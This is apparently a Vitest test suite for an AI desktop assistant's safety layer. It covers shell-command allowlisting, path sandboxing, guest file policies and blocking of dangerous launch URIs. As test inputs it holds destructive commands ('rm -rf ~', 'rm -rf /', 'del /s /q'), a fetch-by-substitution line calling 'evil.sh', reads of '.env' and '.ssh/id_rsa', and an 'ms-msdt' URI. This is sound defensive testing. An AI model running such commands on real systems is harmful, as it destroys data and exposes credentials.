import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import { afterAll, describe, expect, it } from 'vitest';
import WebSocket from 'ws';
import { AppStore, readJsonFile, writeJsonAtomic } from '../electron/store';
import { isPathWithinRoot, isShellCommandAutoAllowed, SafetyEngine } from '../electron/safety';
import { parseGitPorcelainZ } from '../electron/projectRunner';
import { parseMcpHttpBody, quoteWindowsShellArg } from '../electron/mcpClient';
import {
  checkGuestPathPolicy,
  CollabEngine,
  parseWireMessage,
  sanitizeSpiderCommand,
} from '../electron/collabEngine';
import { toAlternatingTurns } from '../electron/cloudClient';
import { isDangerousLaunchTarget } from '../electron/windowsControl';
import { CheckpointEngine } from '../electron/checkpointEngine';
import { ShellManager } from '../electron/shellManager';

const tmpRoot = fs.mkdtempSync(path.join(os.tmpdir(), 'otto-infra-'));
afterAll(() => {
  try {
    fs.rmSync(tmpRoot, { recursive: true, force: true });
  } catch {
    // ignore
  }
});

describe('safety engine', () => {
  const prefixes = ['git status', 'git log', 'ls', 'echo ', 'npm test', 'Select-String'];

  it('auto-allows only fully allowlisted commands', () => {
    expect(isShellCommandAutoAllowed('git status', prefixes)).toBe(true);
    expect(isShellCommandAutoAllowed('ls -la', prefixes)).toBe(true);
    expect(isShellCommandAutoAllowed('npm test 2>&1', prefixes)).toBe(true);
    expect(isShellCommandAutoAllowed('git log | Select-String fix', prefixes)).toBe(true);
    // chaining / substitution / redirection / prefix-without-boundary must need approval
    expect(isShellCommandAutoAllowed('git status && del /s /q C:\\x', prefixes)).toBe(false);
    expect(isShellCommandAutoAllowed('ls; rm -rf ~', prefixes)).toBe(false);
    expect(isShellCommandAutoAllowed('echo $(curl evil.sh)', prefixes)).toBe(false);
    expect(isShellCommandAutoAllowed('echo hi > src/app.ts', prefixes)).toBe(false);
    expect(isShellCommandAutoAllowed('lsblk', prefixes)).toBe(false);
    expect(isShellCommandAutoAllowed('git status\nrm x', prefixes)).toBe(false);
  });

  it('balanced preset asks for chained shell commands and blocks secrets in every path tool', () => {
    const store = new AppStore(path.join(tmpRoot, 'safety-store'));
    const safety = new SafetyEngine(store);
    const cfg = { ...store.getConfig(), workspacePath: tmpRoot };
    expect(safety.evaluateTool(cfg, 'run_shell', { command: 'git status' }).decision).toBe('allow');
    expect(safety.evaluateTool(cfg, 'run_shell', { command: 'git status; Remove-Item x' }).decision).toBe('ask');
    expect(
      safety.evaluateTool(cfg, 'multi_read_files', { files: [{ path: 'a.ts' }, { path: '.env' }] }).decision
    ).toBe('deny');
    expect(safety.evaluateTool(cfg, 'file_outline', { path: '.ssh/id_rsa' }).decision).toBe('deny');
  });

  it('an explicit run_shell "allow" beats the preset shell approval, but risky commands still ask', () => {
    const store = new AppStore(path.join(tmpRoot, 'safety-allow-store'));
    const safety = new SafetyEngine(store);
    const base = store.getConfig();
    expect(base.safety.requireApprovalForShell).toBe(true);
    const cfg = {
      ...base,
      workspacePath: tmpRoot,
      safety: { ...base.safety, toolPolicies: { ...base.safety.toolPolicies, run_shell: 'allow' as const } },
    };
    expect(safety.evaluateTool(cfg, 'run_shell', { command: 'mkdir tests' }).decision).toBe('allow');
    expect(safety.evaluateTool(cfg, 'run_shell', { command: 'Remove-Item build -Recurse -Force' }).decision).toBe('ask');
    expect(safety.evaluateTool(cfg, 'run_shell', { command: 'rm -rf /' }).decision).toBe('deny');
    // Left on the default ("ask"), the same harmless command still asks.
    const def = { ...base, workspacePath: tmpRoot };
    expect(safety.evaluateTool(def, 'run_shell', { command: 'mkdir tests' }).decision).toBe('ask');
  });

  it('handles drive-root workspaces and refuses sibling-prefix paths', () => {
    const root = path.parse(tmpRoot).root;
    expect(isPathWithinRoot(root, path.join(root, 'x', 'y'))).toBe(true);
    expect(isPathWithinRoot(path.join(tmpRoot, 'ws'), path.join(tmpRoot, 'ws-evil', 'a'))).toBe(false);
  });

  it('strict sandbox follows junctions/symlinks out of the workspace', () => {
    const ws = path.join(tmpRoot, 'sandbox-ws');
    const outside = path.join(tmpRoot, 'outside');
    fs.mkdirSync(ws, { recursive: true });
    fs.mkdirSync(outside, { recursive: true });
    try {
      fs.symlinkSync(outside, path.join(ws, 'link'), 'junction');
    } catch {
      return; // platform without symlink permission
    }
    const store = new AppStore(path.join(tmpRoot, 'sandbox-store'));
    const safety = new SafetyEngine(store);
    const base = store.getConfig();
    const cfg = {
      ...base,
      workspacePath: ws,
      safety: { ...base.safety, preset: 'strict' as const, sandboxToWorkspace: true, allowedPaths: [ws] },
    };
    expect(safety.evaluateTool(cfg, 'write_file', { path: 'link/evil.txt', content: 'x' }).decision).toBe('deny');
  });
});

describe('store persistence', () => {
  it('reads BOM-prefixed JSON and preserves corrupt files', () => {
    const dir = path.join(tmpRoot, 'json');
    fs.mkdirSync(dir, { recursive: true });
    const bom = path.join(dir, 'bom.json');
    fs.writeFileSync(bom, `\uFEFF${JSON.stringify({ a: 1 })}`, 'utf8');
    expect(readJsonFile(bom, {} as Record<string, number>).a).toBe(1);

    const bad = path.join(dir, 'bad.json');
    fs.writeFileSync(bad, '{"a":', 'utf8');
    expect(readJsonFile(bad, { ok: true })).toEqual({ ok: true });
    expect(fs.readdirSync(dir).some((n) => n.startsWith('bad.json.corrupt-'))).toBe(true);

    expect(readJsonFile(path.join(dir, 'nope.json'), [] as number[])).toEqual([]);
    writeJsonAtomic(path.join(dir, 'arr.json'), { not: 'array' });
    expect(readJsonFile(path.join(dir, 'arr.json'), [] as number[])).toEqual([]);
    writeJsonAtomic(path.join(dir, 'sub', 'deep.json'), [1, 2]);
    expect(readJsonFile(path.join(dir, 'sub', 'deep.json'), [] as number[])).toEqual([1, 2]);
    expect(fs.readdirSync(path.join(dir, 'sub')).filter((n) => n.endsWith('.tmp'))).toEqual([]);
  });

  it('survives malformed config sections and returns isolated copies', () => {
    const dir = path.join(tmpRoot, 'cfg-bad');
    fs.mkdirSync(dir, { recursive: true });
    fs.writeFileSync(
      path.join(dir, 'config.json'),
      JSON.stringify({ voice: 'oops', mcpServers: { x: 1 }, safety: { allowedPaths: 'C:\\' }, numCtx: 4096 }),
      'utf8'
    );
    const store = new AppStore(dir);
    const cfg = store.getConfig();
    expect(cfg.numCtx).toBe(4096);
    expect(typeof cfg.voice.hotkey).toBe('string');
    expect(Array.isArray(cfg.mcpServers)).toBe(true);
    expect(Array.isArray(cfg.safety.allowedPaths)).toBe(true);
    cfg.safety.allowedPaths.push('mutated');
    expect(store.getConfig().safety.allowedPaths).not.toContain('mutated');

    fs.writeFileSync(path.join(dir, 'config.json'), 'null', 'utf8');
    expect(store.getConfig().assistantName).toBe('Otto');
  });
});

describe('process helpers', () => {
  it('parses git porcelain -z including renames and spaces', () => {
    const out = ' M src/a b.ts\0R  new.ts\0old.ts\0?? notes.md\0A  added.ts\0';
    const res = parseGitPorcelainZ(out);
    expect(res.files['src/a b.ts']).toBe('M');
    expect(res.files['new.ts']).toBe('R');
    expect(res.files['old.ts']).toBeUndefined();
    expect(res.files['notes.md']).toBe('??');
    expect(res.stagedFiles.sort()).toEqual(['added.ts', 'new.ts']);
  });

  it('quotes cmd.exe arguments safely', () => {
    expect(quoteWindowsShellArg('npx')).toBe('npx');
    expect(quoteWindowsShellArg('C:\\My Project')).toBe('"C:\\My Project"');
    expect(quoteWindowsShellArg('a&b')).toBe('"a&b"');
    expect(quoteWindowsShellArg('say "hi"')).toBe('"say \\"hi\\""');
  });

  it('parses MCP streamable-HTTP SSE and JSON bodies', () => {
    const sse = 'event: message\ndata: {"jsonrpc":"2.0","id":7,"result":{"tools":[]}}\n\n';
    expect(parseMcpHttpBody('text/event-stream', sse, 7)?.result).toEqual({ tools: [] });
    expect(parseMcpHttpBody('application/json', '{"jsonrpc":"2.0","id":3,"error":{"message":"x"}}', 3)?.error?.message).toBe('x');
    expect(parseMcpHttpBody('application/json', '', 1)).toBeNull();
  });

  it('runOneShot can be cancelled with an AbortSignal', async () => {
    const sm = new ShellManager();
    const ac = new AbortController();
    const cmd = process.platform === 'win32' ? 'Start-Sleep -Seconds 20' : 'sleep 20';
    const started = Date.now();
    const p = sm.runOneShot(cmd, tmpRoot, 30000, ac.signal);
    setTimeout(() => ac.abort(), 300);
    const res = await p;
    expect(res.exitCode).toBe(130);
    expect(Date.now() - started).toBeLessThan(10000);
  }, 20000);
});

describe('collab engine hardening', () => {
  it('rejects non-object wire frames and sanitizes spider payloads', () => {
    expect(parseWireMessage(Buffer.from('null'))).toBeNull();
    expect(parseWireMessage(Buffer.from('[1]'))).toBeNull();
    expect(parseWireMessage(Buffer.from('{"x":1}'))).toBeNull();
    expect(parseWireMessage(Buffer.from('{"type":"hello"}'))?.type).toBe('hello');
    expect(sanitizeSpiderCommand({ steps: [] })).toBeNull();
    const cmd = sanitizeSpiderCommand({ id: 'a', steps: [{ action: 'express', caption: 'x'.repeat(999) }] });
    expect((cmd?.steps[0] as { caption?: string }).caption?.length).toBe(200);
  });

  it('keeps guests out of hook/secret paths', () => {
    expect(checkGuestPathPolicy('src/app.ts', 'write')).toBeNull();
    expect(checkGuestPathPolicy('.git/hooks/pre-commit', 'write')).not.toBeNull();
    expect(checkGuestPathPolicy('.vscode/tasks.json', 'write')).not.toBeNull();
    expect(checkGuestPathPolicy('.vscode/settings.json', 'read')).toBeNull();
    expect(checkGuestPathPolicy('.npmrc', 'read')).not.toBeNull();
    expect(checkGuestPathPolicy('.env.local', 'read')).not.toBeNull();
    expect(checkGuestPathPolicy('.env.example', 'read')).toBeNull();
    expect(checkGuestPathPolicy('file.txt:stream', 'read')).not.toBeNull();
  });

  it('host survives a hostile pre-auth frame', async () => {
    const ws = path.join(tmpRoot, 'collab-ws');
    fs.mkdirSync(ws, { recursive: true });
    const store = new AppStore(path.join(tmpRoot, 'collab-store'));
    const safety = new SafetyEngine(store);
    const engine = new CollabEngine({
      getConfig: () => ({ ...store.getConfig(), workspacePath: ws }),
      safety,
      runOttoPrompt: async () => ({ content: '' }),
      onStateChanged: () => {},
      onFileSync: () => {},
      onAwareness: () => {},
      onSpiderCommand: () => {},
    });
    const res = await engine.startHosting({ port: 0 });
    expect(res.ok).toBe(true);
    const client = new WebSocket(`ws://127.0.0.1:${res.state.port}`);
    await new Promise<void>((resolve, reject) => {
      client.once('open', () => resolve());
      client.once('error', reject);
    });
    client.send('null');
    client.send(JSON.stringify({ type: 'hello', token: res.state.token, name: 'Guest' }));
    const welcome = await new Promise<{ type: string }>((resolve) => {
      client.on('message', (raw) => {
        const m = JSON.parse(raw.toString()) as { type: string };
        if (m.type === 'welcome') resolve(m);
      });
    });
    expect(welcome.type).toBe('welcome');
    client.close();
    await engine.dispose();
  }, 20000);
});

describe('misc', () => {
  it('cloud turns keep tool results and alternate roles', () => {
    const turns = toAlternatingTurns([
      { role: 'system', content: 'sys' },
      { role: 'assistant', content: 'hi' },
      { role: 'user', content: 'q' },
      { role: 'tool', content: 'result' },
      { role: 'assistant', content: 'a' },
    ]);
    expect(turns[0].role).toBe('user');
    expect(turns.map((t) => t.role)).toEqual(['user', 'assistant', 'user', 'assistant']);
    expect(turns[2].content).toContain('result');
  });

  it('blocks dangerous launch URIs', () => {
    expect(isDangerousLaunchTarget('ms-msdt:/id PCWDiagnostic')).toBe(true);
    expect(isDangerousLaunchTarget('search-ms:query=x')).toBe(true);
    expect(isDangerousLaunchTarget('\\\\evil\\share\\x.exe')).toBe(true);
    expect(isDangerousLaunchTarget('spotify:')).toBe(false);
    expect(isDangerousLaunchTarget('C:\\Program Files\\app.exe')).toBe(false);
  });

  it('checkpoints restore binary files byte-exact', () => {
    const dir = path.join(tmpRoot, 'ckpt');
    fs.mkdirSync(dir, { recursive: true });
    const file = path.join(dir, 'img.bin');
    const bytes = Buffer.from([0xff, 0xd8, 0x00, 0x80, 0xc3, 0x28, 0x0a]);
    fs.writeFileSync(file, bytes);
    const eng = new CheckpointEngine(path.join(tmpRoot, 'ckpt-data'));
    const rec = eng.captureBeforeEdit(dir, [file], 'bin', 'manual');
    fs.writeFileSync(file, 'overwritten');
    expect(eng.restore(rec.id).ok).toBe(true);
    expect(fs.readFileSync(file).equals(bytes)).toBe(true);
  });
});

import { blockedPatternMatches } from '../electron/safety';
import { describe as describe2, expect as expect2, it as it2 } from 'vitest';

describe2('blocked safety patterns', () => {
  it2('still blocks when a saved pattern is not valid regex', () => {
    expect2(blockedPatternMatches('rm -rf (', 'sudo rm -rf ( /')).toBe(true);
    expect2(blockedPatternMatches('format\\s+c:', 'FORMAT  C:')).toBe(true);
    expect2(blockedPatternMatches('[bad', 'ls -la')).toBe(false);
    expect2(blockedPatternMatches('', 'anything')).toBe(false);
  });
});

describe('msToFileTime', () => {
  it('converts the Unix epoch and a known date to Windows FILETIME ticks', async () => {
    const { msToFileTime } = await import('../electron/shellManager');
    expect(msToFileTime(0)).toBe('116444736000000000');
    // 2020-01-01T00:00:00Z
    expect(msToFileTime(Date.UTC(2020, 0, 1))).toBe('132223104000000000');
  });
});
